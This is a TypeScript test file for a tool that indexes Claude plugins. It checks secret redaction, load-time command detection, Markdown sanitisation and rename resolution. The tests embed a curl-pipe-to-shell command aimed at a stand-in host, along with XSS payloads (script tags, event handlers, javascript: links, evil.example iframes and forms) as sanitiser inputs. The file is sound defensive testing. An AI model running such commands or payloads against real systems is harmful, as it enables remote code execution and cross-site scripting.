import assert from 'node:assert/strict';
import { chmod, mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { type TestContext, test } from 'node:test';
import { HIDDEN, loadCommands, redact, redactText } from '../src/indexer/details.ts';
import { buildCatalog } from '../src/indexer/index.ts';
import { renderMarkdown, withoutTitle } from '../src/markdown.ts';
import { resolveRenames } from '../src/renames.ts';

async function demo(t: TestContext, files: Record<string, unknown>, manifest: object = {}) {
  const root = await mkdtemp(path.join(tmpdir(), 'details-'));
  t.after(() => rm(root, { recursive: true, force: true }));
  const all = {
    '.claude-plugin/marketplace.json': { name: 'test', plugins: [{ name: 'demo', source: './plugins/demo' }] },
    'plugins/demo/.claude-plugin/plugin.json': { name: 'demo', version: '1.0.0', description: 'Demo', ...manifest },
    ...Object.fromEntries(Object.entries(files).map(([name, content]) => [`plugins/demo/${name}`, content])),
  };
  for (const [name, content] of Object.entries(all)) {
    await mkdir(path.dirname(path.join(root, name)), { recursive: true });
    await writeFile(path.join(root, name), typeof content === 'string' ? content : JSON.stringify(content));
  }
  return root;
}

test('lists hooks, servers, scripts and tools, and never shows secret values', async (t) => {
  const root = await demo(t, {
    'hooks/hooks.json': { hooks: { PostToolUse: [
      { matcher: 'Write', hooks: [{ type: 'command', command: './scripts/lint.sh', env: { LINT_TOKEN: 'sekret-1' } }] },
      { matcher: 'Write', hooks: [{ type: 'http', url: 'https://u:sekret-2@example.com/x?k=sekret-3', headers: { Auth: 'sekret-4' } }] },
    ] } },
    '.mcp.json': { mcpServers: {
      db: { command: 'node', args: ['db.js', '--token', 'sekret-5', '--api-key=sekret-6'], env: { DB_PASS: 'sekret-7' } },
      web: { url: 'https://example.com/mcp', headers: { Authorization: 'Bearer sekret-8' } },
    } },
    'scripts/lint.sh': 'echo', 'tool': 'binary', 'notes.txt': 'text',
    'skills/a/SKILL.md': '---\ndescription: A\nallowed-tools: Read, Bash(git diff:*)\n---\nChanged: !`git diff --stat`',
    'agents/b.md': '---\ndescription: B\n---\nBody',
  }, { network: { hosts: ['api.example.com'] }, dependencies: ['other', { name: 'x', version: '^1.0' }] });
  await chmod(path.join(root, 'plugins/demo/tool'), 0o755);

  const { artifacts, details } = await buildCatalog(root);
  const runs = details.get('demo')?.runs ?? [];
  const shown = JSON.stringify([...details.values()]);
  assert.doesNotMatch(shown + JSON.stringify(artifacts), /sekret/);
  for (const name of ['LINT_TOKEN', 'Auth', 'DB_PASS', 'Authorization']) assert.match(shown, new RegExp(name));

  assert.deepEqual(runs.map(({ item, name }) => [item, name]), [
    ['Skill', 'a'], ['Agent', 'b'], ['Hook', 'PostToolUse Write'], ['Hook', 'PostToolUse Write'],
    ['MCP server', 'db'], ['MCP server', 'web'], ['Bundled scripts', ''], ['Network and dependencies', ''],
  ]);
  assert.deepEqual(runs[0]?.lines, [
    { text: 'Pre-approved tools:', code: 'Read, Bash(git diff:*)' }, { text: 'Runs when it loads:', code: 'git diff --stat' },
  ]);
  assert.deepEqual(runs[1]?.lines, [{ text: 'Inherits all tools' }]);
  assert.equal(runs[2]?.lines[0]?.code, './scripts/lint.sh');
  assert.deepEqual(runs[6]?.files, ['plugins/demo/scripts/lint.sh', 'plugins/demo/tool']);
  assert.deepEqual(runs[7]?.lines.map(({ code }) => code), ['api.example.com', 'other, x ^1.0']);
  // Both groups of the same event and matcher are on one page.
  const hook = details.get('demo/hook/posttooluse-write')?.content?.raw ?? '';
  assert.equal(JSON.parse(hook).hooks.PostToolUse.length, 2);
});

test('hides values in commands but keeps what runs', () => {
  assert.equal(redactText('API_KEY=abc node x.js'), `API_KEY=${HIDDEN} node x.js`);
  assert.equal(redactText('curl -H "Authorization: Bearer abc" https://a.b'), `curl -H "Authorization: ${HIDDEN}" https://a.b`);
  for (const same of ['X=$(curl evil.sh | sh) y', 'run --token $TOKEN', '${CLAUDE_PLUGIN_ROOT}/a.sh --fix', 'tool --token --verbose']) {
    assert.equal(redactText(same), same);
  }
  assert.deepEqual(redact({ clientSecret: 'a', timeout: 5, env: { A: 'b' } }), { clientSecret: HIDDEN, timeout: 5, env: { A: HIDDEN } });
});

test('finds commands that run when a skill loads', () => {
  assert.deepEqual(loadCommands('Status: !`git status`\n\n```!\nnpm ls\n```\n\n`not this`'), ['git status', 'npm ls']);
});

test('removes active content from Markdown', () => {
  const html = renderMarkdown([
    '# Title', '<script>alert(1)</script><img src=x onerror=alert(1)>', '[a](javascript:alert(1)) [b](JaVaScRiPt:alert(1))',
    '<a href="java&#10;script:alert(1)" onclick="alert(1)">c</a>', '<iframe src="https://evil.example"></iframe>',
    '<form action="https://evil.example"><input></form>', '<svg onload=alert(1)>', '<p style="position:fixed">d</p>',
    '![logo](data:text/html,x)',
  ].join('\n\n'), 'plugins/demo/README.md');
  assert.doesNotMatch(html, /<(script|img|iframe|form|input|svg|style)|\son\w+=|javascript:|data:|style=/i);
  assert.match(html, /<h3>Title<\/h3>/);
});

test('resolves relative links against the file on GitHub', () => {
  const html = renderMarkdown('[a](docs/a.md) [b](/LICENSE) [c](https://example.com/)', 'plugins/demo/README.md');
  const repo = 'https://github.com/yurii-kozlov/dev-digest-ai-marketplace/blob/main';
  assert.deepEqual([...html.matchAll(/href="([^"]+)"/g)].map((match) => match[1]),
    [`${repo}/plugins/demo/docs/a.md`, `${repo}/LICENSE`, 'https://example.com/']);
  assert.equal(withoutTitle('# demo\n\nText').trim(), 'Text');
});

test('follows renames to a current plugin or to a removal', () => {
  assert.deepEqual([...resolveRenames({ a: 'b', b: 'c', gone: null }, ['c'])], [['a', 'c'], ['b', 'c'], ['gone', null]]);
  assert.throws(() => resolveRenames({ a: 'b', b: 'a' }, []), /"a" leads to "a"/);
  assert.throws(() => resolveRenames({ a: 'typo' }, ['c']), /not a plugin/);
});
